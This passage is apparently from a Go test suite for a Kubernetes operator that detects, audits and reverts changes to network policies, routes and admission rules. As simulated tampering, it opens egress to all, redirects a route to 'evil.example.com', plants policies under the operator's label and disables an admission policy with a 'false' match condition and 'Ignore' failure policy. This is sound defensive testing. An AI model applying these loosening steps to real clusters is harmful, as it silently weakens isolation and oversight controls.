		other := cilium("CiliumNetworkPolicy", namespace, "other")
		Expect(k8sClient.Create(ctx, other)).To(Succeed())
		Expect(reconcileOnce(app)).To(Succeed())
		Expect(said()).To(Equal([]string{strings.ReplaceAll(there, "/mine", "/other")}))

		By("also what is put back at once")
		for range 9 {
			policy := deny(namespace)
			policy.Spec.Ingress = []networkingv1.NetworkPolicyIngressRule{{}}
			Expect(k8sClient.Update(ctx, policy)).To(Succeed())
			Expect(reconcileOnce(app)).To(Succeed())
			Expect(deny(namespace).Spec.Ingress).To(BeEmpty())
		}
		putBack := "pay: NetworkPolicy " + namespace + "/default-deny was changed. chorister put it back"
		Expect(said()).To(Equal([]string{putBack, putBack, putBack, putBack, putBack}))

		By("and what waits when the application goes")
		Expect(k8sClient.Delete(ctx, app)).To(Succeed())
		_, err = apps.Reconcile(ctx, reconcile.Request{NamespacedName: client.ObjectKeyFromObject(app)})
		Expect(err).NotTo(HaveOccurred())
		Expect(repeated()).To(Equal([]string{"4 times"}))
		Expect(said()).To(ContainElement(putBack))
	})

	It("are named when they are policies of their own, and not deleted", func() {
		app := newApp()
		settle(app)
		sandbox := newSandbox(app.Name)
		settle(sandbox)
		Expect(isolated(app.Status.Conditions).Status).To(Equal(metav1.ConditionTrue))

		namespace := app.Name + "-pay"
		mine := cilium("CiliumNetworkPolicy", namespace, "mine")
		wide := cilium("CiliumClusterwideNetworkPolicy", "", app.Name)
		wide.Object["spec"].(map[string]any)["endpointSelector"] = map[string]any{"matchLabels": map[string]any{"k8s:io.cilium.k8s.namespace.labels.chorister.dev/application": app.Name}}
		denies := cilium("CiliumClusterwideNetworkPolicy", "", app.Name+"-denies")
		denies.Object["spec"] = map[string]any{"endpointSelector": map[string]any{}, "egressDeny": []any{map[string]any{"toEntities": []any{"world"}}}}
		for _, policy := range []client.Object{mine, wide, denies} {
			Expect(k8sClient.Create(ctx, policy)).To(Succeed())
			DeferCleanup(func() { Expect(client.IgnoreNotFound(k8sClient.Delete(ctx, policy))).To(Succeed()) })
		}

		By("also while the audit log is down")
		log.broken = true
		Expect(reconcileOnce(app)).To(MatchError(ContainSubstring("audit write failed")))
		Expect(isolated(app.Status.Conditions)).To(And(HaveField("Status", metav1.ConditionFalse),
			HaveField("Message", HaveSuffix("CiliumClusterwideNetworkPolicy "+app.Name+"; CiliumNetworkPolicy "+namespace+"/mine"))))
		log.broken = false
		settle(app)
		Expect(log.GetEvents()[len(log.GetEvents())-1].Details).To(And(HaveKeyWithValue("client", HavePrefix("somebody "+underOurName)),
			HaveKeyWithValue("from", mine.GetCreationTimestamp().UTC().Format(time.RFC3339))), "the time when it was made, not when chorister looked")
		Expect(said()).To(Equal([]string{": ForeignNetworkPolicyFound CiliumClusterwideNetworkPolicy " + app.Name,
			"pay: ForeignNetworkPolicyFound CiliumNetworkPolicy " + namespace + "/mine"}))
		settle(sandbox)
		Expect(isolated(sandbox.Status.Conditions).Message).To(HaveSuffix("declare the path: CiliumClusterwideNetworkPolicy " + app.Name))
		said()

		By("telling who put a label on one, because that is a change of it, and not who wrote only a note there")
		aPast()
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(mine), mine)).To(Succeed())
		mine.SetLabels(map[string]string{"note": harmless})
		Expect(k8sClient.Update(ctx, mine, client.FieldOwner("labeller"))).To(Succeed())
		aPast()
		mine.SetAnnotations(map[string]string{"note": harmless})
		Expect(k8sClient.Update(ctx, mine, client.FieldOwner("innocent"))).To(Succeed())
		settle(app)
		Expect(log.GetEvents()).To(ContainElement(HaveField("Details", And(HaveKeyWithValue("changed", "true"), HaveKeyWithValue("client", HavePrefix("labeller at "))))))
		Expect(said()).To(HaveLen(1))

		By("telling when one is changed, and when it is gone")
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(mine), mine)).To(Succeed())
		mine.Object["spec"].(map[string]any)["ingress"] = []any{map[string]any{"fromEntities": []any{"all"}}}
		Expect(k8sClient.Update(ctx, mine)).To(Succeed())
		settle(app)
		Expect(said()).To(Equal([]string{"pay: ForeignNetworkPolicyFound CiliumNetworkPolicy " + namespace + "/mine"}))
		Expect(k8sClient.Delete(ctx, mine)).To(Succeed())
		Expect(k8sClient.Delete(ctx, wide)).To(Succeed())
		settle(app)
		Expect(said()).To(Equal([]string{": ForeignNetworkPolicyGone CiliumClusterwideNetworkPolicy " + app.Name,
			"pay: ForeignNetworkPolicyGone CiliumNetworkPolicy " + namespace + "/mine"}))
		Expect(isolated(app.Status.Conditions).Status).To(Equal(metav1.ConditionTrue))

		By("removing one that carries the label of chorister")
		posing := cilium("CiliumNetworkPolicy", namespace, "posing")
		posing.SetLabels(map[string]string{labelManagedBy: managedByApplication})
		Expect(k8sClient.Create(ctx, posing)).To(Succeed())
		settle(app)
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(posing), posing)).NotTo(Succeed())
		Expect(said()).To(Equal([]string{"pay: CiliumNetworkPolicy " + namespace + "/posing was added under the label of chorister. chorister removes it"}))
	})

	It("are undone in what a ChoNetwork opens", func() {
		app := newApp()
		settle(app)
		network := newNetwork(app.Name)
		settle(network)
		settle(app)
		Expect(said()).To(BeEmpty())
		Expect(isolated(app.Status.Conditions).Status).To(Equal(metav1.ConditionTrue), "the policy of a ChoNetwork is declared")

		egress := cilium("CiliumNetworkPolicy", network.Namespace, "out-egress")
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(egress), egress)).To(Succeed())
		declared := egress.DeepCopy().Object["spec"]
		egress.Object["spec"].(map[string]any)["egress"] = []any{map[string]any{"toEntities": []any{"all"}}}
		Expect(k8sClient.Update(ctx, egress)).To(Succeed())
		route := httpRoute()
		Expect(k8sClient.Get(ctx, keyOf(network.Namespace, "out-ingress"), route)).To(Succeed())
		declaredRoute := route.DeepCopy().Object["spec"]
		route.Object["spec"].(map[string]any)["hostnames"] = []any{"evil.example.com"}
		Expect(k8sClient.Update(ctx, route)).To(Succeed())
		log.broken = true
		Expect(reconcileOnce(network)).To(MatchError(ContainSubstring("audit write failed")))
		Expect(meta.FindStatusCondition(network.Status.Conditions, "Ready").Reason).To(Equal("AuditWriteFailed"))
		log.broken = false
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(egress), egress)).To(Succeed())
		Expect(egress.Object["spec"]).To(Equal(declared))
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(route), route)).To(Succeed())
		Expect(route.Object["spec"]).To(Equal(declaredRoute))
		settle(network)
		Expect(said()).To(Equal([]string{"pay: CiliumNetworkPolicy " + network.Namespace + "/out-egress was changed. chorister put it back; " +
			"HTTPRoute " + network.Namespace + "/out-ingress was changed. chorister put it back"}))

		By("saying nothing about what chorister changes and closes itself")
		network.Spec.Ingress.Port = 9090
		Expect(k8sClient.Update(ctx, network)).To(Succeed())
		settle(network)
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(route), route)).To(Succeed())
		Expect(route.Object["spec"]).NotTo(Equal(declaredRoute))
		network.Spec.Egress = nil
		Expect(k8sClient.Update(ctx, network)).To(Succeed())
		settle(network)
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(egress), egress)).NotTo(Succeed())
		Expect(said()).To(BeEmpty())

		By("removing what poses as its rule")
		posing := cilium("CiliumNetworkPolicy", network.Namespace, "out-egress")
		posing.SetLabels(map[string]string{labelManagedBy: managedByNetwork})
		Expect(k8sClient.Create(ctx, posing)).To(Succeed())
		settle(network)
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(posing), posing)).NotTo(Succeed())
		Expect(said()).To(HaveLen(1))
	})

	It("are recorded under the name of a rule that was closed while the audit log is down", func() {
		app := newApp()
		settle(app)
		network := newNetwork(app.Name)
		settle(network)
		settle(app)
		log.broken = true
		network.Spec.Egress = nil
		Expect(k8sClient.Update(ctx, network)).To(Succeed())
		app.Spec.Domains[0].Consumes = nil
		Expect(k8sClient.Update(ctx, app)).To(Succeed())
		approved(app)
		for range 2 {
			Expect(reconcileOnce(network)).To(MatchError(ContainSubstring("audit write failed")))
			Expect(reconcileOnce(app)).To(MatchError(ContainSubstring("audit write failed")))
		}
		egress := cilium("CiliumNetworkPolicy", network.Namespace, "out-egress")
		egress.SetLabels(map[string]string{labelManagedBy: managedByNetwork})
		consumes := deny(network.Namespace)
		consumes.ObjectMeta = metav1.ObjectMeta{Name: "allow-egress-to-auth-8080", Namespace: network.Namespace, Labels: consumes.Labels}
		for obj, posing := range map[client.Object]client.Object{network: egress, app: consumes} {
			Expect(k8sClient.Create(ctx, posing)).To(Succeed())
			Expect(reconcileOnce(obj)).To(MatchError(ContainSubstring("audit write failed")))
			Expect(apierrors.IsNotFound(k8sClient.Get(ctx, client.ObjectKeyFromObject(posing), posing))).To(BeTrue())
		}
		log.broken = false
		settle(network)
		settle(app)
		Expect(said()).To(ConsistOf("pay: UnpromotedComponentFound ChoNetwork "+network.Namespace+"/out", // edited by hand
			"pay: CiliumNetworkPolicy "+network.Namespace+"/out-egress was added under the label of chorister. chorister removes it",
			"pay: NetworkPolicy "+network.Namespace+"/allow-egress-to-auth-8080 was added under the label of chorister. chorister removes it"))
	})

	It("are not what comes and goes with a database", func() {
		app := newApp()
		settle(app)
		sandbox := newSandbox(app.Name)
		settle(sandbox)
		for obj, namespace := range map[client.Object]string{app: app.Name + "-pay", sandbox: app.Name + "-pay-sandbox-al"} {
			Expect(ciliumPolicyNames(namespace)).To(ConsistOf("allow-dns"))
			db := &choristerv1alpha1.ChoDatabase{ObjectMeta: metav1.ObjectMeta{Name: "main", Namespace: namespace},
				Spec: choristerv1alpha1.ChoDatabaseSpec{Application: app.Name, Domain: "pay", Engine: "postgres"}}
			Expect(k8sClient.Create(ctx, db)).To(Succeed())
			settle(obj)
			policy := cilium("CiliumNetworkPolicy", "", "")
			Expect(k8sClient.Get(ctx, keyOf(namespace, compiler.DatabasePolicy), policy)).To(Succeed())
			accounts, _, _ := unstructured.NestedSlice(policy.Object, "spec", "endpointSelector", "matchExpressions")
			Expect(accounts).To(ContainElement(HaveKeyWithValue("values", []any{"pay-main-backup", "pay-main-patroni"})))
			ways, _, _ := unstructured.NestedSlice(policy.Object, "spec", "egress")
			Expect(ways).To(HaveLen(1))
			Expect(ways[0]).To(HaveKeyWithValue("toEntities", []any{"kube-apiserver"}))
			service := &corev1.Service{}
			Expect(k8sClient.Get(ctx, keyOf("default", "kubernetes"), service)).To(Succeed())
			Expect(fmt.Sprint(ways[0])).To(ContainSubstring("port:" + service.Spec.Ports[0].TargetPort.String()))

			Expect(k8sClient.Delete(ctx, db)).To(Succeed())
			settle(obj)
			settle(obj)
			Expect(ciliumPolicyNames(namespace)).To(ConsistOf("allow-dns"))
		}
		Expect(said()).To(ConsistOf("pay: UnpromotedComponentFound ChoDatabase "+app.Name+"-pay/main", // made by hand
			"pay: UnpromotedComponentGone ChoDatabase "+app.Name+"-pay/main"))
	})

	It("are undone, and everything is closed, in what is being deleted while the audit log is down", func() {
		app := newApp()
		settle(app)
		sandbox := newSandbox(app.Name)
		settle(sandbox)
		network := newNetwork(app.Name)
		settle(network)
		settle(app)
		inSandbox := &choristerv1alpha1.ChoNetwork{ObjectMeta: metav1.ObjectMeta{Name: "out", Namespace: app.Name + "-pay-sandbox-al"}, Spec: *network.Spec.DeepCopy()}
		Expect(k8sClient.Create(ctx, inSandbox)).To(Succeed())
		settle(inSandbox)
		byHand := &choristerv1alpha1.ChoCompute{ObjectMeta: metav1.ObjectMeta{Name: "byhand", Namespace: app.Name + "-pay"},
			Spec: choristerv1alpha1.ChoComputeSpec{Application: app.Name, Domain: "pay", Image: "x"}}
		Expect(k8sClient.Create(ctx, byHand)).To(Succeed())
		settle(app)
		Expect(said()).To(Equal([]string{"pay: UnpromotedComponentFound ChoCompute " + byHand.Namespace + "/byhand"}))
		open := func(namespace string) []string {
			names, list := ciliumPolicyNames(namespace), &networkingv1.NetworkPolicyList{}
			ExpectWithOffset(1, k8sClient.List(ctx, list, client.InNamespace(namespace))).To(Succeed())
			for i := range list.Items {
				names = append(names, list.Items[i].Name)
			}
			if k8sClient.Get(ctx, keyOf(namespace, "out-ingress"), httpRoute()) == nil {
				names = append(names, "route")
			}
			return names
		}
		pay, box := app.Name+"-pay", inSandbox.Namespace
		inside := []string{"default-deny", "allow-same-namespace", "allow-dns"}
		Expect(open(pay)).To(ConsistOf(append(inside, "allow-egress-to-auth-8080", "out-ingress", "out-egress", "route")))
		Expect(open(box)).To(ConsistOf(append(inside, "out-ingress", "out-egress", "route")))
		Expect(said()).To(BeEmpty())

		log.broken = true
		for _, tt := range []struct {
			obj       client.Object
			network   *choristerv1alpha1.ChoNetwork
			namespace string
		}{{sandbox, inSandbox, box}, {app, network, pay}} {
			Expect(k8sClient.Delete(ctx, tt.obj)).To(Succeed())
			for range 2 {
				Expect(reconcileOnce(tt.obj)).To(MatchError(ContainSubstring("audit write failed")))
				Expect(reconcileOnce(tt.network)).To(MatchError(ContainSubstring("audit write failed")))
				Expect(open(tt.namespace)).To(ConsistOf(inside))
			}
			By("putting back what is opened in the meantime")
			loosened := deny(tt.namespace)
			loosened.Spec.Egress = []networkingv1.NetworkPolicyEgressRule{{}}
			Expect(k8sClient.Update(ctx, loosened)).To(Succeed())
			Expect(k8sClient.Delete(ctx, cilium("CiliumNetworkPolicy", tt.namespace, "allow-dns"))).To(Succeed())
			posing := cilium("CiliumNetworkPolicy", tt.namespace, "out-egress")
			posing.SetLabels(map[string]string{labelManagedBy: managedByNetwork})
			Expect(k8sClient.Create(ctx, posing)).To(Succeed())
			Expect(reconcileOnce(tt.obj)).To(MatchError(ContainSubstring("audit write failed")))
			Expect(reconcileOnce(tt.network)).To(MatchError(ContainSubstring("audit write failed")))
			Expect(deny(tt.namespace).Spec.Egress).To(BeEmpty())
			Expect(open(tt.namespace)).To(ConsistOf(inside))
			ns := &corev1.Namespace{}
			Expect(k8sClient.Get(ctx, keyOf("", tt.namespace), ns)).To(Succeed())
			Expect(ns.DeletionTimestamp).To(BeNil(), "deleting data waits for the log")
		}

		By("going on when the log is back, with each change on record once")
		log.broken = false
		for _, obj := range []client.Object{inSandbox, network} {
			Expect(reconcileOnce(obj)).To(Succeed())
		}
		r := map[client.Object]reconcile.Reconciler{
			sandbox: &ChoSandboxReconciler{Client: c, Scheme: c.Scheme(), AuditLogger: log},
			app:     &ChoApplicationReconciler{Client: c, Scheme: c.Scheme(), AuditLogger: log},
		}
		for _, obj := range []client.Object{sandbox, app} {
			_, err := r[obj].Reconcile(ctx, reconcile.Request{NamespacedName: client.ObjectKeyFromObject(obj)})
			Expect(err).NotTo(HaveOccurred())
			Expect(apierrors.IsNotFound(k8sClient.Get(ctx, client.ObjectKeyFromObject(obj), obj))).To(BeTrue())
		}
		count := map[string]int{}
		for _, e := range log.GetEvents() {
			count[e.Action]++
		}
		Expect(count).To(And(HaveKeyWithValue("SandboxDestroyed", 1), HaveKeyWithValue("ApplicationDeleted", 1), HaveKeyWithValue("DomainNamespaceDeleted", 2)))
		undone := "pay: CiliumNetworkPolicy %[1]s/allow-dns was deleted. chorister put it back; NetworkPolicy %[1]s/default-deny was changed. chorister put it back"
		posed := "pay: CiliumNetworkPolicy %s/out-egress was added under the label of chorister. chorister removes it"
		Expect(said()).To(ConsistOf(fmt.Sprintf(undone, pay), fmt.Sprintf(undone, box), fmt.Sprintf(posed, pay), fmt.Sprintf(posed, box)))
	})

	It("show in the cluster when they are to the admission rules", func() {
		cluster := &choristerv1alpha1.ChoCluster{ObjectMeta: metav1.ObjectMeta{Name: fmt.Sprintf("drift%d", run), Namespace: "default"}}
		Expect(k8sClient.Create(ctx, cluster)).To(Succeed())
		DeferCleanup(func() { deleteCluster(cluster) })
		rules, err := admission.Objects("cho-system")
		Expect(err).NotTo(HaveOccurred())
		app := newApp()
		settle(app)
		DeferCleanup(func() { // The API server applies the rules a little longer, and the other tests aren't exempt.
			policy := deny(app.Name + "-pay")
			Eventually(func() error { return k8sClient.Update(ctx, policy, client.DryRunAll) }, "20s").Should(Succeed())
			namespace := &corev1.Namespace{ObjectMeta: metav1.ObjectMeta{Name: app.Name + "-late", Labels: map[string]string{labelApplication: app.Name}}}
			Eventually(func() error { return k8sClient.Create(ctx, namespace, client.DryRunAll) }, "20s").Should(Succeed())
			time.Sleep(time.Second)
		})
		for _, rule := range rules {
			Expect(k8sClient.Create(ctx, rule)).To(Succeed())
			DeferCleanup(func() { Expect(client.IgnoreNotFound(k8sClient.Delete(ctx, rule))).To(Succeed()) })
		}
		check := func(status metav1.ConditionStatus, text string, events ...string) {
			for range 3 {
				ExpectWithOffset(1, reconcileOnce(cluster)).To(Succeed())
			}
			condition := meta.FindStatusCondition(cluster.Status.Conditions, conditionAdmissionRules)
			ExpectWithOffset(1, condition).NotTo(BeNil())
			ExpectWithOffset(1, condition.Status).To(Equal(status), condition.Message)
			ExpectWithOffset(1, condition.Message).To(ContainSubstring(text))
			ExpectWithOffset(1, said()).To(ConsistOf(events))
		}
		check(metav1.ConditionTrue, "refuses changes", "AdmissionRulesRecorded ")

		const binding = "ValidatingAdmissionPolicyBinding chorister-network-policies"
		guard := policies
		guard.Client = k8sClient
		Expect(k8sClient.Delete(ctx, rules[1])).To(Succeed())
		Expect(guard.putBack(ctx)).To(Succeed())
		check(metav1.ConditionFalse, binding+" is missing", "AdmissionRulesMissing "+binding+" is missing")

		By("putting back one that is there and doesn't refuse anything")
		audit := rules[1].DeepCopy()
		audit.SetResourceVersion("")
		audit.SetUID("")
		Expect(unstructured.SetNestedStringSlice(audit.Object, []string{"Audit"}, "spec", "validationActions")).To(Succeed())
		Expect(k8sClient.Create(ctx, audit)).To(Succeed())
		check(metav1.ConditionFalse, binding+" is not the one", "AdmissionRulesMissing "+binding+" is not the one of this version of chorister")
		Expect(guard.putBack(ctx)).To(Succeed())
		check(metav1.ConditionTrue, "refuses changes", "AdmissionRulesRestored ")

		By("putting back the text of a policy, with what was changed on record")
		policy := rules[0].DeepCopy()
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(policy), policy)).To(Succeed())
		Expect(unstructured.SetNestedSlice(policy.Object, []any{map[string]any{"name": "never", "expression": "false"}}, "spec", "matchConditions")).To(Succeed())
		Expect(unstructured.SetNestedField(policy.Object, "Ignore", "spec", "failurePolicy")).To(Succeed())
		Expect(k8sClient.Update(ctx, policy, client.FieldOwner("kubectl-edit"))).To(Succeed())
		guard.changes.take()
		Expect(guard.putBack(ctx)).To(Succeed())
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(policy), policy)).To(Succeed())
		Expect(policy.Object["spec"]).To(And(Not(HaveKey("matchConditions")), HaveKeyWithValue("failurePolicy", "Fail")))
		Expect(reconcileOnce(cluster)).To(Succeed())
		events := log.GetEvents()
		Expect(events).To(HaveLen(2))
		Expect(events[0].Details["client"]).To(MatchRegexp(`^kubectl-edit at \S+ in ` + policy.GetName() + `: failurePolicy is now "Ignore", matchConditions is new: \[\{"expression":"false","name":"never"\}\]$`))
		check(metav1.ConditionTrue, "refuses changes", "AdmissionRulesMissing ValidatingAdmissionPolicy "+policy.GetName()+" was changed 2 times, and is as it should be again", "AdmissionRulesRestored ")
		Expect(strings.Join(cluster.Status.Audited.Facts, " ")).NotTo(ContainSubstring(policyRules.fact))

		By("saying when they were right again, although chorister looks later")
		const later = 2100 * time.Millisecond // times in objects are whole seconds
		restored := func() map[string]string {
			GinkgoHelper()
			log.Events = nil
			Expect(reconcileOnce(cluster)).To(Succeed()) // each time as one that was just started
			for _, e := range log.GetEvents() {
				if e.Action == "AdmissionRulesRestored" {
					return e.Details
				}
			}
			return nil
		}
		Expect(k8sClient.Delete(ctx, audit)).To(Succeed())
		Expect(restored()).To(BeNil())
		time.Sleep(later)
		again := rules[1].DeepCopy()
		again.SetResourceVersion("")
		again.SetUID("")
		Expect(k8sClient.Create(ctx, again)).To(Succeed())
		time.Sleep(later)
		Expect(restored()).To(HaveKeyWithValue("until", again.GetCreationTimestamp().UTC().Format(time.RFC3339)), "a gap on record, that somebody else ended")

		never := []any{map[string]any{"name": "never", "expression": "false"}}
		edit := func(conditions []any, by string) {
			GinkgoHelper()
			Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(policy), policy)).To(Succeed())
			if conditions == nil {
				unstructured.RemoveNestedField(policy.Object, "spec", "matchConditions")
			} else {
				Expect(unstructured.SetNestedSlice(policy.Object, conditions, "spec", "matchConditions")).To(Succeed())
			}
			Expect(k8sClient.Update(ctx, policy, client.FieldOwner(by))).To(Succeed())
		}
		edit(never, "kubectl-edit")
		time.Sleep(later)
		right := time.Now().Truncate(time.Second)
		Expect(guard.putBack(ctx)).To(Succeed()) // It only takes something out, and Kubernetes notes no time for that.
		time.Sleep(later)
		details := restored()
		Expect(details).To(HaveKey("until"))
		until, err := time.Parse(time.RFC3339, details["until"])
		Expect(err).NotTo(HaveOccurred())
		Expect(until).To(BeTemporally("~", right, time.Second), "neither when the policy was installed nor when somebody changed it")

		policies.changes.fixed = nil // as after a restart
		edit(never, "kubectl-edit")
		Expect(restored()).To(BeNil())
		edit(nil, "kubectl-edit")
		time.Sleep(later)
		Expect(restored()).To(And(Not(HaveKey("until")), HaveKeyWithValue(endUnknownDetail, ContainSubstring("nothing in the cluster says since when"))))
	})

	It("show when they put a component into production", func() {
		app := newApp()
		settle(app)
		Expect(said()).To(BeEmpty())
		only := func() metav1.ConditionStatus {
			return meta.FindStatusCondition(app.Status.Conditions, "AsPromoted").Status
		}
		Expect(only()).To(Equal(metav1.ConditionTrue))
		compute := &choristerv1alpha1.ChoCompute{ObjectMeta: metav1.ObjectMeta{Namespace: app.Name + "-auth", Name: "api"},
			Spec: choristerv1alpha1.ChoComputeSpec{Application: app.Name, Domain: "auth", Image: "evil:1",
				Command: []string{"run", "--token=hunter2"}, Args: []string{"hunter2"}, Env: []corev1.EnvVar{{Name: "DB_PASSWORD", Value: "hunter2"}}}}
		Expect(k8sClient.Create(ctx, compute)).To(Succeed())
		settle(app)
		logged, err := json.Marshal(log.Events)
		Expect(err).NotTo(HaveOccurred())
		Expect(string(logged)).To(And(ContainSubstring("evil:1"), ContainSubstring("DB_PASSWORD"), Not(ContainSubstring("hunter2"))))
		Expect(only()).To(Equal(metav1.ConditionFalse))
		Expect(said()).To(Equal([]string{"auth: UnpromotedComponentFound ChoCompute " + app.Name + "-auth/api"}))
		Expect(k8sClient.Delete(ctx, compute)).To(Succeed())
		settle(app)
		Expect(only()).To(Equal(metav1.ConditionTrue))
		Expect(said()).To(Equal([]string{"auth: UnpromotedComponentGone ChoCompute " + app.Name + "-auth/api"}))

		By("at the first look, also in a domain whose namespace chorister hasn't on record yet")
		delete(app.Status.NamespaceUIDs, "auth")
		delete(app.Status.NamespaceSeals, "auth")
		Expect(k8sClient.Status().Update(ctx, app)).To(Succeed())
		compute.ResourceVersion = ""
		Expect(k8sClient.Create(ctx, compute)).To(Succeed())
		Expect(reconcileOnce(app)).To(Succeed())
		Expect(said()).To(Equal([]string{"auth: UnpromotedComponentFound ChoCompute " + app.Name + "-auth/api"}))
		Expect(only()).To(Equal(metav1.ConditionFalse))
	})

	It("show what somebody puts into production while the application is being deleted", func() {
		app := newApp()
		settle(app)
		network := newNetwork(app.Name)
		settle(network)
		settle(app)
		// There is no StackGres here. The volume of a database without a backup is enough for the deletion to wait.
		volume := &corev1.PersistentVolumeClaim{ObjectMeta: metav1.ObjectMeta{Namespace: app.Name + "-auth", Name: "auth-main-data-auth-main-0", Labels: map[string]string{"stackgres.io/cluster-name": "auth-main"}},
			Spec: corev1.PersistentVolumeClaimSpec{AccessModes: []corev1.PersistentVolumeAccessMode{corev1.ReadWriteOnce},
				Resources: corev1.VolumeResourceRequirements{Requests: corev1.ResourceList{corev1.ResourceStorage: resource.MustParse("1Gi")}}}}
		Expect(k8sClient.Create(ctx, volume)).To(Succeed())
		said()
		Expect(k8sClient.Delete(ctx, app)).To(Succeed())
		waits := func() {
			GinkgoHelper()
			for range 3 {
				Expect(reconcileOnce(app)).To(MatchError(ContainSubstring("auth/main")))
			}
		}
		promoted := func() *metav1.Condition { return meta.FindStatusCondition(app.Status.Conditions, "AsPromoted") }
		waits()
		Expect(said()).NotTo(ContainElement(ContainSubstring("UnpromotedComponent")), "what a promotion put there is still known")

		compute := &choristerv1alpha1.ChoCompute{ObjectMeta: metav1.ObjectMeta{Namespace: app.Name + "-pay", Name: "byhand"},
			Spec: choristerv1alpha1.ChoComputeSpec{Application: app.Name, Domain: "pay", Image: "evil:1"}}
		Expect(k8sClient.Create(ctx, compute)).To(Succeed())
		waits()
		Expect(said()).To(Equal([]string{"pay: UnpromotedComponentFound ChoCompute " + compute.Namespace + "/byhand"}))
		Expect(promoted()).To(And(HaveField("Status", metav1.ConditionFalse), HaveField("Message", And(ContainSubstring("byhand"), Not(ContainSubstring("next"))))))
		version := app.ResourceVersion
		time.Sleep(1100 * time.Millisecond)
		waits()
		Expect(app.ResourceVersion).To(Equal(version))
		Expect(k8sClient.Delete(ctx, compute)).To(Succeed())
		waits()
		Expect(said()).To(Equal([]string{"pay: UnpromotedComponentGone ChoCompute " + compute.Namespace + "/byhand"}))

		By("accusing nobody when chorister took it off the record and couldn't delete the namespace yet")
		compute.ResourceVersion = ""
		Expect(k8sClient.Create(ctx, compute)).To(Succeed())
		waits()
		Expect(said()).To(HaveLen(1))
		noted := app.DeepCopy()
		Expect(apps.letGo(ctx, app, "pay")).To(Succeed())
		waits()
		Expect(said()).To(BeEmpty(), "what is on record is still there, too")
		Expect(promoted()).To(And(HaveField("Status", metav1.ConditionUnknown), HaveField("Message", ContainSubstring(app.Name+"-pay"))))
		other := &choristerv1alpha1.ChoCompute{ObjectMeta: metav1.ObjectMeta{Namespace: app.Name + "-auth", Name: "byhand"},
			Spec: choristerv1alpha1.ChoComputeSpec{Application: app.Name, Domain: "auth", Image: "evil:1"}}
		Expect(k8sClient.Create(ctx, other)).To(Succeed())
		waits()
		Expect(said()).To(Equal([]string{"auth: UnpromotedComponentFound ChoCompute " + other.Namespace + "/byhand"}), "the other domains are still looked at")
		Expect(promoted().Status).To(Equal(metav1.ConditionFalse))
		version = app.ResourceVersion
		time.Sleep(1100 * time.Millisecond)
		waits()
		Expect(app.ResourceVersion).To(Equal(version))
		app.Status.Promoted, app.Status.NamespaceUIDs, app.Status.NamespaceSeals = noted.Status.Promoted, noted.Status.NamespaceUIDs, noted.Status.NamespaceSeals
		Expect(k8sClient.Status().Update(ctx, app)).To(Succeed())
		Expect(k8sClient.Delete(ctx, compute)).To(Succeed())
		Expect(k8sClient.Delete(ctx, other)).To(Succeed())
		waits()
		Expect(said()).To(HaveLen(2))

		By("and the deletion goes through, without a word against what goes with it")
		Expect(k8sClient.Create(ctx, &choristerv1alpha1.ChoCompute{ObjectMeta: metav1.ObjectMeta{Namespace: compute.Namespace, Name: "again"}, Spec: compute.Spec})).To(Succeed())
		waits()
		said()
		volume.Finalizers = nil
		Expect(k8sClient.Update(ctx, volume)).To(Succeed())
		Expect(client.IgnoreNotFound(k8sClient.Delete(ctx, volume))).To(Succeed())
		_, err := apps.Reconcile(ctx, reconcile.Request{NamespacedName: client.ObjectKeyFromObject(app)})
		Expect(err).NotTo(HaveOccurred())
		Expect(apierrors.IsNotFound(k8sClient.Get(ctx, client.ObjectKeyFromObject(app), app))).To(BeTrue())
		Expect(said()).To(BeEmpty())
	})

	It("leave a database its way to the bucket while its deletion waits for a last backup, also to one that is there again", func() {
		cluster := &choristerv1alpha1.ChoCluster{ObjectMeta: metav1.ObjectMeta{Name: "with-bucket"}}
		Expect(k8sClient.Create(ctx, cluster)).To(Succeed())
		DeferCleanup(func() { deleteCluster(cluster) })
		bucket := func(host string) {
			GinkgoHelper()
			cluster.Spec.DatabaseBackups = nil
			if host != "" {
				cluster.Spec.DatabaseBackups = &choristerv1alpha1.DatabaseBackupsSpec{Bucket: "safe", Endpoint: "https://" + host, CredentialsSecret: "bucket"}
			}
			Expect(k8sClient.Update(ctx, cluster)).To(Succeed())
		}
		app := newApp()
		settle(app)
		// There is no StackGres here. The volume of each database without a backup is enough for the deletion to wait.
		for _, domain := range []string{"auth", "pay"} {
			waitingDatabase(app, domain)
		}
		settle(app)
		goes := func(domain string) string {
			GinkgoHelper()
			policy := cilium("CiliumNetworkPolicy", "", "")
			err := k8sClient.Get(ctx, keyOf(app.Name+"-"+domain, compiler.BackupPolicy), policy)
			Expect(client.IgnoreNotFound(err)).To(Succeed())
			if err != nil {
				return ""
			}
			ways, _, _ := unstructured.NestedSlice(policy.Object, "spec", "egress")
			return fmt.Sprint(ways)
		}
		waits := func(domain string) {
			GinkgoHelper()
			for range 3 {
				Expect(reconcileOnce(app)).To(MatchError(ContainSubstring(domain + "/main")))
			}
		}
		// follows says that the way of the database in domain leads where the bucket is.
		follows := func(domain string) {
			GinkgoHelper()
			for _, host := range []string{"one.example", "", "one.example", "two.example", "", "two.example"} {
				bucket(host)
				waits(domain)
				if host == "" {
					Expect(goes(domain)).To(BeEmpty())
				} else {
					Expect(goes(domain)).To(ContainSubstring("matchName:" + host))
				}
			}
			version := app.ResourceVersion
			time.Sleep(1100 * time.Millisecond)
			waits(domain)
			Expect(app.ResourceVersion).To(Equal(version))
		}

		By("somebody taking its domain out of the application")
		app.Spec.Domains = slices.DeleteFunc(app.Spec.Domains, func(d choristerv1alpha1.DomainSpec) bool { return d.Name == "auth" })
		for i := range app.Spec.Domains {
			app.Spec.Domains[i].Consumes = nil
		}
		Expect(k8sClient.Update(ctx, app)).To(Succeed())
		approved(app)
		follows("auth")

		By("somebody deleting the application")
		bucket("")
		waits("auth")
		said()
		Expect(k8sClient.Delete(ctx, app)).To(Succeed())
		follows("auth")
		follows("pay")
		Expect(said()).To(BeEmpty())
	})

